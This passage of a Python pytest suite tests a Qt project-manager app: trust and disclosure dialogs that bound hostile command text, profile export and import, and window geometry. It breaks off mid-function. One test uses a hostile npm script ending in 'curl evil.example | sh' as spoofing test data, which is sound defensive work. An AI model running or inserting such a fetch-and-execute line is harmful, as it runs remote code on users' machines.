def trust_prompt_width(window, monkeypatch, script: str) -> float:
    """How wide the real dialog lays one npm script line out."""
    dialog = asked_dialog(
        monkeypatch,
        lambda: window._confirm_dialog(
            Path("/srv/a"), "npm", ("npm", "run", "dev"), (("dev", script),)
        ),
    )
    return drawn_size(dialog).width()


@pytest.mark.parametrize(
    "space",
    [" ", " ", " ", "　", "  "],
    ids=["SPACE", "NO-BREAK-SPACE", "EM-SPACE", "IDEOGRAPHIC-SPACE", "ALTERNATING"],
)
def test_a_long_run_of_spaces_cannot_push_an_npm_script_out_of_the_prompt(
    qtbot, built, monkeypatch, space
) -> None:
    """LWSM-1523 point 4: spaces are not a control character, so a script of
    `vite`, three thousand spaces and `&& curl evil` laid the prompt out
    thousands of pixels wide with the dangerous part off screen. A run is
    shown as its length instead.

    Asserted as a width against a control carrying the longest run left
    as typed, so the runner's font cancels out.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    tail = "&& curl evil.example | sh"

    control = trust_prompt_width(window, monkeypatch, "vite" + " " * 8 + tail)
    hostile = trust_prompt_width(window, monkeypatch, "vite" + space * 3000 + tail)
    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "vite" + space * 3000 + tail),),
    )

    assert hostile <= control * 1.5
    assert tail in text
    assert not re.search(r"\s{9}", text), "a run of blanks reached the prompt"


def test_a_short_run_of_spaces_is_shown_as_typed(qtbot, built, monkeypatch) -> None:
    """The guard is for a run that lays the prompt out, not for the double
    space a real command line has."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "vite" + " " * 8 + "--open"),),
    )

    assert "dev: vite" + " " * 8 + "--open" in text


def disclosure_command(window, monkeypatch, cmdline: str) -> str:
    """The Command section of the disclosure box, as the box would show it."""
    holder = types.SimpleNamespace(pid=4242, cmdline=cmdline)
    dialog = asked_dialog(
        monkeypatch, lambda: window._disclose_dialog(Path("/srv/a"), holder)
    )
    return (
        dialog.view.toPlainText().split("Command:\n", 1)[1].split("\n\nStarted:", 1)[0]
    )


def test_a_long_holder_command_line_is_bounded_with_a_visible_ellipsis(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1523 point 2: a foreign command line, up to the kernel's limit, went
    into the box unclipped, so a hostile holder could push `Continue?` and the
    buttons off screen. The bound is longer than a display name's, because the
    arguments are what the user judges the process by."""
    from lwsm.questiontext import MAX_COMMAND_CHARS

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    shown = disclosure_command(window, monkeypatch, "node server.js " + "x" * 100_000)

    assert len(shown) == MAX_COMMAND_CHARS
    assert shown.endswith("…")
    assert shown.startswith("node server.js x")


def test_a_holder_command_line_of_ordinary_length_is_shown_whole(
    qtbot, built, monkeypatch
) -> None:
    """The shared display-name clip is 120 characters, which would cut a real
    `node` line before its last arguments. Dies on reusing it here."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    cmdline = "node /home/u/app/server.js " + " ".join(f"--opt{n}=v" for n in range(30))
    assert 200 < len(cmdline) < 400

    assert disclosure_command(window, monkeypatch, cmdline) == cmdline


def test_a_holder_command_line_cannot_add_a_line_or_a_blank_run(
    qtbot, built, monkeypatch
) -> None:
    """The escape the other fields get covers the command too, and the bound
    counts what is SHOWN: a thousand newlines are escaped to two characters
    each before the clip, not clipped as one character each."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    forged = disclosure_command(window, monkeypatch, "a\n\nContinue?\n" + "\n" * 1000)
    blanks = disclosure_command(window, monkeypatch, "a" + " " * 5000 + "b")

    assert "\n" not in forged
    assert forged.startswith("a\\n\\nContinue?\\n")
    assert blanks == "a\\s{5000}b"


def test_a_run_of_blank_looking_letters_is_shown_as_a_count(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1608 (review row 11.3). The run guard took space separators (Zs)
    only, so Hangul fillers (Lo) and the blank Braille pattern (So), which
    draw as nothing, still widened the prompt.

    Dies on a guard that knows only Zs."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    for filler in map(chr, (0x3164, 0xFFA0, 0x115F, 0x1160, 0x2800)):
        shown = disclosure_command(window, monkeypatch, "a" + filler * 50 + "b")
        assert shown == "a\\s{50}b", hex(ord(filler))


def test_an_absent_holder_command_line_reads_as_unknown(
    qtbot, built, monkeypatch
) -> None:
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    assert disclosure_command(window, monkeypatch, "") == "?"


# --- LWSM-1148: exporting a profile, and merging one back in -----------------


def profile_window(
    qtbot,
    built,
    records,
    tmp_path: Path,
    *,
    to_save: str | None = None,
    to_open: str | None = None,
    load=None,
    saves: list | None = None,
    rescan: bool = True,
    save_raises: Exception | None = None,
    **seams,
) -> tuple[MainWindow, ProjectController]:
    """A window whose registry is reachable and whose file dialogs are fakes.

    Both pickers are injected in every test here for `SettingsDialog`'s reason:
    a real `QFileDialog` blocks the event loop with nobody to click it, which
    is a hang rather than a failure.
    """
    controller = build_controller(built, list(records), FakeProbe())

    def fake_save(path, merged, *, load) -> None:
        if save_raises is not None:
            raise save_raises
        if saves is not None:
            saves.append((path, list(merged), load))

    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=fake_save,
    )
    context = mergetask.RescanContext(
        roots=(tmp_path / "roots",),
        scan=lambda _roots: scanner.ScanResult(
            projects=(), timed_out=False, unlistable_roots=()
        ),
        now=lambda: "2026-08-21T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context if rescan else None,
        projects_file=files,
        load=load if load is not None else LoadResult([], [], 0),
        choose_profile_to_save=lambda: to_save,
        choose_profile_to_open=lambda: to_open,
        **seams,
    )
    qtbot.addWidget(window)
    return window, controller


def test_the_file_menu_offers_export_and_import(qtbot, built, tmp_path) -> None:
    """Asserted as the whole list, like the Settings menu beside it, so an
    entry added without a decision about its placement lands here."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    assert entry_texts(window._file_menu) == [
        "&Rescan projects",
        "&Export profile...",
        "&Import profile...",
        "&Quit",
    ]
    assert all("&" in text for text in entry_texts(window._file_menu))


def test_the_profile_entries_are_absent_without_a_registry(qtbot, built) -> None:
    """Both or neither. Exporting needs the `LoadResult` its gate reads and
    importing needs somewhere to write back to, so a window holding neither
    gets no entry rather than one that reports a failure when chosen."""
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))

    assert window._export_action is None
    assert window._import_action is None
    assert "&Export profile..." not in entry_texts(window._file_menu)


def test_saving_needs_the_registry_file_and_not_a_rescan(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1358. Every writer saved through the Rescan context, so a window
    without Rescan could not hide a project, store a browser choice, export
    or import. Given the registry file and no rescan, all of those work and
    only Rescan is missing."""
    saves: list = []
    controller = build_controller(built, [record("a", 3000)], FakeProbe())
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        projects_file=registry.ProjectsFile(
            tmp_path / "projects.json",
            save=lambda path, records, *, load: saves.append(list(records)),
        ),
        load=LoadResult([], [], 0),
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    assert entry_texts(window._file_menu) == [
        "&Export profile...",
        "&Import profile...",
        "&Quit",
    ]
    window.set_project_hidden(controller.records()[0].path, True)
    assert saves and [r.hidden for r in saves[-1]] == [True]


def test_export_writes_a_profile_that_loads_back(qtbot, built, tmp_path) -> None:
    """End to end through the seam: the file the picker named holds exactly
    the controller's records."""
    profile = tmp_path / "saved.json"
    records = two_rows()
    window, _ = profile_window(qtbot, built, records, tmp_path, to_save=str(profile))

    window._export_action.trigger()

    assert registry.load_projects(profile).records == records
    assert str(profile) in message_of(window)


def test_a_bare_export_name_gets_the_json_suffix_the_import_filter_shows(
    qtbot, built, tmp_path
) -> None:
    """A name typed without a suffix is saved as `<name>.json`, because the
    Import dialog lists only `*.json` and would hide the file (LWSM-1569)."""
    records = two_rows()
    window, _ = profile_window(
        qtbot, built, records, tmp_path, to_save=str(tmp_path / "backup")
    )

    window._export_action.trigger()

    assert registry.load_projects(tmp_path / "backup.json").records == records


def test_an_import_that_is_interrupted_is_not_swallowed(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """`KeyboardInterrupt` is not "the import could not be applied": it
    propagates, and the `finally` still gives the controls back (LWSM-1569)."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    def interrupted(*_args, **_kwargs):
        raise KeyboardInterrupt

    monkeypatch.setattr(window, "_apply_merge", interrupted)
    window._rescan_in_flight = True

    with pytest.raises(KeyboardInterrupt):
        window._on_import_done(mergetask.Imported(registry.MergeResult([], [], {}), {}))

    assert window._rescan_in_flight is False


def test_a_cancelled_export_writes_nothing(qtbot, built, tmp_path) -> None:
    """The picker returning None is the user pressing Cancel, and it must not
    reach the writer or the banner."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path, to_save=None)

    window._export_action.trigger()

    assert list(tmp_path.glob("*.json")) == []
    assert message_of(window) == ""


def test_an_export_refusal_reaches_the_status_bar(qtbot, built, tmp_path) -> None:
    """A refused export must SAY so. A silent one leaves the user believing
    they hold a known-good configuration they do not have."""
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_save=str(tmp_path / "saved.json"),
        load=LoadResult(records=[], reasons=["bad row"], rows_refused=1),
    )

    window._export_action.trigger()

    message = message_of(window)
    assert "Profile not saved" in message
    assert "incomplete" in message
    assert not (tmp_path / "saved.json").exists()


def test_an_export_written_but_not_made_durable_is_called_saved(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """review-code 2026-10-08 L07-M1: `RegistryNotDurable` is a
    `RegistryError`, so a profile that WAS written, with only its survival of
    a crash in doubt, was reported "Profile not saved" — and a user who
    believes that may delete the file or export again somewhere else. Worded
    as `_write_records` words the same case (known-issue-047)."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(tmp_path / "saved.json")
    )

    def written_not_durable(*_args, **_kwargs) -> None:
        raise registry.RegistryNotDurable("fsync of the directory failed")

    monkeypatch.setattr(registry, "export_profile", written_not_durable)

    window._export_action.trigger()

    message = message_of(window)
    assert "not saved" not in message, message
    assert "may not survive a crash" in message, message
    assert "fsync of the directory failed" in message, message


def test_a_successful_export_reaches_the_log(qtbot, built, tmp_path, caplog) -> None:
    """LWSM-1529 point 1: `design.md § Observability`, every config write."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(tmp_path / "saved.json")
    )

    with caplog.at_level(logging.INFO, logger="lwsm.mainwindow"):
        window._export_action.trigger()

    assert "the profile was exported" in caplog.text


def test_an_export_bug_is_logged_and_named_as_internal(
    qtbot, built, tmp_path, caplog, monkeypatch
) -> None:
    """LWSM-1529 point 2. Driven through the menu, where Qt prints and drops an
    escaping exception: nothing reached the banner or the log."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(tmp_path / "saved.json")
    )

    def broken(*_args, **_kwargs) -> None:
        raise TypeError("a bug, not a full disk")

    monkeypatch.setattr(registry, "export_profile", broken)

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._export_action.trigger()

    assert any(r.exc_info and r.exc_info[0] is TypeError for r in caplog.records)
    message = message_of(window)
    assert "internal error" in message, message
    assert "a bug, not a full disk" not in message, message


def test_an_import_bug_is_logged_and_named_as_internal(
    qtbot, built, tmp_path, caplog, monkeypatch
) -> None:
    """LWSM-1529 point 2, the import side of the same slot."""
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(tmp_path / "in.json")
    )

    def broken(*_args, **_kwargs) -> None:
        raise TypeError("a bug, not a bad file")

    monkeypatch.setattr(registry, "load_projects", broken)

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._import_action.trigger()

    assert any(r.exc_info and r.exc_info[0] is TypeError for r in caplog.records)
    message = message_of(window)
    assert "internal error" in message, message
    assert "a bug, not a bad file" not in message, message
    assert window._import_action.isEnabled()


def write_profile(tmp_path: Path, projects: list[dict]) -> Path:
    profile = tmp_path / "profile.json"
    profile.write_text(
        json.dumps({"schema_version": 1, "projects": projects}), encoding="utf-8"
    )
    return profile


def test_import_restores_the_user_half_saves_it_and_updates_the_controller(
    qtbot, built, tmp_path
) -> None:
    """The three things an import has to do, asserted together — a merge that
    is computed and never written is the shape LWSM-1136 shipped."""
    saves: list = []
    profile = write_profile(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile", "port_override": 9100}],
    )
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(saves) == 1, timeout=3000)

    restored = controller.records()[0]
    assert restored.name == "a-from-profile"
    assert restored.port_override == 9100
    # The detected half stays this machine's.
    assert restored.port == 5005
    assert len(saves) == 1
    assert saves[0][1] == controller.records()
    assert "Import:" in message_of(window)


def test_an_import_is_refused_when_the_profile_had_any_refusal(
    qtbot, built, tmp_path
) -> None:
    """The guarantee `user_half_applied` rests on, and the reason it needs no
    per-field qualifier.

    A field refusal keeps the row and drops the field, so a profile with one
    hand-typed `"port_override": "9100"` would otherwise restore a user half
    with a hole in it — writing `None` over a stored override, which is the
    exact defect the LWSM-1007 gate caught on the rescan merge.
    """
    saves: list = []
    profile = write_profile(
        tmp_path, [{"path": "/srv/a", "name": "a", "port_override": "9100"}]
    )
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    before = controller.records()

    window._import_action.trigger()

    assert controller.records() == before
    assert saves == []
    assert "Profile not loaded" in message_of(window)


def test_an_unreadable_profile_is_refused(qtbot, built, tmp_path) -> None:
    """`load_projects` raising is reported, never allowed to escape a menu
    trigger — PySide6 swallows what escapes a slot."""
    profile = tmp_path / "profile.json"
    profile.write_text("{not json", encoding="utf-8")
    saves: list = []
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    before = controller.records()

    window._import_action.trigger()

    assert controller.records() == before
    assert saves == []
    assert "Profile not loaded" in message_of(window)


def test_a_cancelled_import_changes_nothing(qtbot, built, tmp_path) -> None:
    saves: list = []
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=None, saves=saves
    )
    before = controller.records()

    window._import_action.trigger()

    assert controller.records() == before
    assert saves == []
    assert message_of(window) == ""


def test_import_is_disabled_while_a_rescan_is_in_flight(qtbot, built, tmp_path) -> None:
    """Not tidiness: a rescan that started first writes last, so an imported
    user half would be silently dropped by it. Export is left alone because it
    only reads.

    This drives `_set_registry_writers_enabled`, which is the one place the flight state
    reaches any control; that the rescan flow calls it is pinned by the button
    tests above.
    """
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    window._set_registry_writers_enabled(False)
    assert not window._import_action.isEnabled()
    assert window._export_action.isEnabled()

    window._set_registry_writers_enabled(True)
    assert window._import_action.isEnabled()


@pytest.mark.parametrize("with_rescan", [True, False])
def test_an_import_merges_off_the_gui_thread(
    qtbot, built, tmp_path, monkeypatch, with_rescan
) -> None:
    """LWSM-1517: the merge resolves every stored and every imported path,
    and a project on a hard-mounted share whose server is down blocks there.
    Run in the menu's slot, that froze the window. Profiles need no rescan
    context (LWSM-1358), so a window without one must still import."""
    on_gui_thread: list[bool] = []
    real = registry.merge_imported

    def recording(stored, imported):
        on_gui_thread.append(threading.current_thread() is threading.main_thread())
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", recording)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, controller = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        saves=saves,
        rescan=with_rescan,
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(saves) == 1, timeout=3000)

    assert on_gui_thread == [False]
    assert controller.records()[0].name == "a-from-profile"
    assert "Import:" in message_of(window)
    assert window._import_action.isEnabled()


def test_rescan_waits_while_an_import_is_merging(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """One merge at a time, the reason Import is disabled during a rescan:
    each merge starts from the records it was handed, so whichever lands
    second would write over the other's result."""
    release = threading.Event()
    real = registry.merge_imported

    def held(stored, imported):
        release.wait(5)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", held)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    try:
        window._import_action.trigger()
        qtbot.waitUntil(lambda: not window._rescan_button.isEnabled(), timeout=3000)
        assert not window._import_action.isEnabled()
        window._rescan_action.trigger()
    finally:
        release.set()
    qtbot.waitUntil(lambda: window._import_action.isEnabled(), timeout=3000)

    assert len(saves) == 1, "a rescan ran while the import was merging"
    assert window._rescan_button.isEnabled()


def test_an_edit_saved_while_an_import_merges_survives_it(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1597: the import merges against the records as they were when it
    STARTED, and the row controls stay live meanwhile. A hide saved while it
    ran, on a row the profile does not name, and a port a poll confirmed, were
    both written back as their old values when the merge landed — after the
    status bar had said the hide was saved. What the profile restores still
    lands."""
    release = threading.Event()
    real = registry.merge_imported

    def held(stored, imported):
        release.wait(5)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", held)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    try:
        window._import_action.trigger()
        qtbot.waitUntil(lambda: not window._import_action.isEnabled(), timeout=3000)
        window.set_project_hidden(Path("/srv/b"), True)
        # What a poll does: learn the port, then save it.
        a, b = controller.records()
        controller.set_records([dataclasses.replace(a, confirmed_port=5006), b])
        window._save_confirmed_ports()
    finally:
        release.set()
    qtbot.waitUntil(lambda: window._import_action.isEnabled(), timeout=3000)

    a, b = controller.records()
    assert a.name == "a-from-profile"
    assert a.confirmed_port == 5006
    assert b.hidden
    assert saves[-1][1] == [a, b]


def test_an_import_keeps_a_field_edited_while_it_ran_and_restores_the_rest(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1597, on a row the profile names: the field the user changed
    while the import ran keeps the user's value, and a field the user left
    alone takes the profile's. Neither the merge's record whole nor the
    current one whole gives both."""
    release = threading.Event()
    real = registry.merge_imported

    def held(stored, imported):
        release.wait(5)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", held)
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile)
    )
    try:
        window._import_action.trigger()
        qtbot.waitUntil(lambda: not window._import_action.isEnabled(), timeout=3000)
        window.set_project_hidden(Path("/srv/a"), True)
    finally:
        release.set()
    qtbot.waitUntil(lambda: window._import_action.isEnabled(), timeout=3000)

    a, _ = controller.records()
    assert a.hidden, "the hide saved during the import was undone"
    assert a.name == "a-from-profile", "the profile's name was not restored"


def test_a_failed_import_merge_says_so_and_ends_the_merge(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """On the worker, an exception escaping the merge must still reach the
    window: otherwise the in-flight flag stays set and Rescan and Import stay
    disabled for the rest of the session."""

    def broken(_stored, _imported):
        raise OSError("the share went away")

    monkeypatch.setattr(registry, "merge_imported", broken)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a"}])
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    before = controller.records()

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "Profile not loaded" in message_of(window), timeout=3000)

    assert "the share went away" in message_of(window)
    assert window._import_action.isEnabled()
    assert window._rescan_button.isEnabled()
    assert controller.records() == before
    assert saves == []


def test_an_import_landing_after_shutdown_writes_nothing(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """`test_a_rescan_landing_after_shutdown_writes_nothing`'s race, for the
    import now that it merges on the same worker: a merge delivered after
    teardown would save over the project list on the way out."""
    monkeypatch.setattr(mainwindow, "RESCAN_STOP_WAIT_MS", 50)
    release = threading.Event()
    real = registry.merge_imported

    def held(stored, imported):
        release.wait(5)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", held)
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), saves=saves
    )
    try:
        window._import_action.trigger()
        qtbot.waitUntil(lambda: window._rescan_in_flight, timeout=2000)

        signals = window._import_signals
        assert signals is not None

        window.shutdown()
        release.set()
        for _ in range(3):
            qtbot.wait(50)

        assert saves == [], "an import wrote the project list after shutdown"
        # LWSM-1233's hazard: the abandoned task emits on this window child.
        assert signals.parent() is None, "the window still owns the import signaller"
    finally:
        release.set()
        assert wait_for_abandoned_pools(5000) == 0


def test_the_profile_entries_retranslate(qtbot, built, tmp_path) -> None:
    """`LanguageChange` has one place to go, and an entry added outside
    `_retranslate_menus` keeps its construction-time empty text."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)

    window._export_action.setText("")
    window._import_action.setText("")
    window.changeEvent(QEvent(QEvent.Type.LanguageChange))

    assert window._export_action.text() == "&Export profile..."
    assert window._import_action.text() == "&Import profile..."


# --- LWSM-1033: window geometry and Centre on screen (ADR-0007) --------------
#
# ADR-0007 is explicit that the verification here is BEHAVIOURAL: these assert
# where the window ENDS UP, never that `move()` or `dbus-send` was called. A
# test asserting the call is exactly the test that passes while OneUp's window
# opens in the wrong place, which is the failure the ADR exists to avoid.
#
# The Wayland branch cannot have a real compositor in the suite, so `fake_kwin`
# stands in for KWin: it reads the script the real `run_kwin_script` wrote,
# parses the coordinates out of it, and applies them. Everything up to the
# D-Bus call is this project's own code — the clamp, the script, the temporary
# file — so what is faked is the compositor, not the mechanism.


@pytest.fixture
def big_screen(monkeypatch) -> QRect:
    """A screen with room for every row at 200 % text: the suite's own is
    800 px wide, which bounds the size floor these tests measure."""
    from PySide6.QtGui import QScreen

    room = QRect(0, 0, 1920, 1080)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: room)
    return room


def geometry_window(qtbot, built, records, **kwargs) -> MainWindow:
    """A window built with LWSM-1033's seams and actually shown.

    Shown, because the restore runs off the first `showEvent` and a
    window that is never shown restores nothing. `waitExposed` is what makes
    the deferred single-shot actually fire.

    **And polled, in that order, because the real app does both.** Without the
    poll no rows ever arrive, so `_apply_default_geometry` returns early and
    every test here silently measures the restore alone — which is
    what a mutation of the remembered-size preference proved on 2026-08-21 by
    surviving the whole suite. A fixture that cannot reach half the mechanism
    reads exactly like a mechanism that is untested.
    """
    controller = build_controller(built, records, FakeProbe(5005))
    window = MainWindow(controller, Theme.default(), [], **kwargs)
    qtbot.addWidget(window)
    with qtbot.waitExposed(window):
        window.show()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(1)
    return window


def wayland_place(applied: list[Rect]):
    """`place_window` with a stand-in for KWin, driven as a Wayland session."""

    def fake_kwin(
        argv: list[str], **_kwargs: object
    ) -> subprocess.CompletedProcess[bytes]:
        for arg in argv:
            if arg.startswith("string:") and arg.endswith(".js"):
                script = Path(arg[len("string:") :]).read_text()
                found = dict(re.findall(r"var ([xy]) = (-?\d+);", script))
                applied.append(Rect(int(found["x"]), int(found["y"]), 0, 0))
        # A KWin that accepted the call — `run_kwin_script` reads the status
        # since LWSM-1170, so a stand-in that returned `None` would raise.
        return subprocess.CompletedProcess(argv, 0, b"", b"")

    return functools.partial(
        placement.place_window,
        environ={"XDG_SESSION_TYPE": "wayland"},
        which=lambda _name: "/usr/bin/dbus-send",
        run=fake_kwin,
    )


# Wider than the list needs, which is as narrow as the window goes, and small
# enough for the offscreen platform's 800 px screen (LWSM-1556, LWSM-1637).
REMEMBERED_WIDTH = 900


def test_the_window_reopens_at_the_remembered_position_off_wayland(
    qtbot, built, big_screen
) -> None:
    """The behaviour the user named, on the branch where `move()` is honoured.

    Asserted on `pos()` rather than `geometry()`: `pos()` is the frame's corner
    and is what `move` sets, and the two differ by the decoration. Storing one
    and restoring through the other is what walks the window across the desktop
    a few pixels per launch.
    """
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(97, 219),
        size=(REMEMBERED_WIDTH, 480),
        place=functools.partial(
            placement.place_window, environ={"XDG_SESSION_TYPE": "x11"}
        ),
    )

    assert (window.pos().x(), window.pos().y()) == (97, 219)
    assert (window.width(), window.height()) == (REMEMBERED_WIDTH, 480)


def test_a_placement_that_clamped_the_size_is_applied_to_the_window(
    qtbot, built, big_screen
) -> None:
    """`place_window` hands back the CLAMPED client size and, on X11, only
    moves. The window applies that size itself, so the position computed for the
    smaller rectangle is not paired with the size it was not computed for."""
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(37, 219),
        size=(REMEMBERED_WIDTH + 100, 480),
        place=lambda target, **_kw: Rect(
            target.x, target.y, target.width - 100, target.height - 60
        ),
    )

    assert (window.width(), window.height()) == (REMEMBERED_WIDTH, 420)


def test_centre_on_a_maximised_window_says_it_did_not_move(qtbot, built) -> None:
    """A maximised window's position is the screen's. Centre must not ask for a
    move that is ignored, or un-maximises the window to honour: it says so."""
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    window.setWindowState(window.windowState() | Qt.WindowState.WindowMaximized)
    assert window.isMaximized()

    window.centre_on_screen()

    assert calls == []
    assert "maximised" in message_of(window)


def test_the_window_reopens_at_the_remembered_position_on_wayland(
    qtbot, built, big_screen
) -> None:
    """The same behaviour on the branch `move()` cannot serve.

    What this proves is that the coordinates KWin is handed are the remembered
    ones — through the real clamp, the real script and the real temporary
    file. It cannot prove KWin honours them; nothing in a test suite can, and
    ADR-0007 accepts that. It DOES prove the Wayland branch does not quietly
    fall through to `move()`, which is the defect that looks like working code.
    """
    # Chosen to fit the offscreen platform's 800x800 screen as it stands, so
    # the clamp is not what this test measures — an unfitting rectangle passes
    # through `clamp_to_screens` and arrives somewhere else entirely, which
    # reads as the Wayland branch being wrong. It has its own test above.
    asked: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        size=(REMEMBERED_WIDTH, 480),
        place=wayland_place(asked),
    )

    assert [(rect.x, rect.y) for rect in asked] == [(100, 200)]
    # The size is Qt's on every platform, so it lands whichever branch ran.
    assert (window.width(), window.height()) == (REMEMBERED_WIDTH, 480)


def test_a_remembered_size_survives_an_empty_project_list(qtbot, built) -> None:
    """`_apply_default_geometry` returns early when there are no rows, so
    without a second application in `_restore_size_and_state` a user with nothing
    detected gets Qt's default size however they left the window.

    The empty list is the whole point of this test rather than an incidental
    fixture choice — every other test here has two rows, so this is the only
    one in which `_apply_default_geometry` cannot run at all.
    """
    window = geometry_window(qtbot, built, [], position=(50, 60), size=(700, 500))

    assert rows_of(window) == [], "the early-return branch is what this drives"
    assert (window.width(), window.height()) == (700, 500)


def test_a_remembered_size_beats_the_measured_default(qtbot, built, big_screen) -> None:
    """LWSM-1149 sizes a first run from its content; LWSM-1033 must not undo
    the user's own choice on every later run. Pinned against the default in one
    test so neither half can hold on its own — a window that ignored BOTH
    would pass either assertion alone."""
    chosen = geometry_window(qtbot, built, two_rows(), position=(0, 0), size=(905, 505))
    measured = geometry_window(qtbot, built, two_rows())

    # Two rows, so `_apply_default_geometry` actually runs — it is the half of
    # the mechanism this test exists for, and it returns early with none.
    assert len(rows_of(chosen)) == 2
    assert (chosen.width(), chosen.height()) == (905, 505)
    assert (measured.width(), measured.height()) != (905, 505)


def oversized() -> tuple[int, int]:
    """A size no attached screen can hold — the 4K-monitor file on a laptop.

    Derived from the running screen rather than written as a constant, because
    the suite's offscreen screen and a real one are different sizes and a
    literal would stop being oversized on one of them.
    """
    room = QApplication.primaryScreen().availableGeometry()
    return room.width() * 3, room.height() * 3


@pytest.mark.parametrize("records", [[], "two"], ids=["empty-list", "two-rows"])
def test_a_size_remembered_from_a_bigger_monitor_opens_inside_this_one(
    qtbot, built, records
) -> None:
    """ADR-0007 requires a restored geometry to be validated against the
    CURRENT screens, and names "sized larger than the current display".

    Measured on 2026-08-25 before the fix: a stored size of three times the
    screen opened at three times the screen on BOTH paths — `_restore_size_and_state`
    applied it verbatim, and where `_apply_default_geometry` had bounded it
    first that ran earlier and was overwritten. Off the edge of the display is
    where the corner that would resize the window back is unreachable.

    Parametrised over the two paths because they are separately reachable and
    were separately broken: with no rows `_apply_default_geometry` returns
    early and never runs at all.
    """
    room = QApplication.primaryScreen().availableGeometry()
    window = geometry_window(
        qtbot,
        built,
        two_rows() if records == "two" else [],
        position=(0, 0),
        size=oversized(),
    )

    assert window.width() <= room.width()
    assert window.height() <= room.height()


def test_kwin_is_asked_for_the_size_the_window_actually_is(qtbot, built) -> None:
    """The rectangle sent to the compositor is the bounded one, not the file's.

    KWin's geometry write is authoritative — `kwin_script` measured that: once
    the script says a size, the client's own `resize` is configured straight
    back to it. So asking for the unbounded remembered size would undo the
    bound on exactly the platform where the user cannot drag the window back,
    and `closeEvent` would then store what KWin imposed.
    """
    asked: list[tuple[int, int]] = []

    def fake_kwin(
        argv: list[str], **_kwargs: object
    ) -> subprocess.CompletedProcess[bytes]:
        for arg in argv:
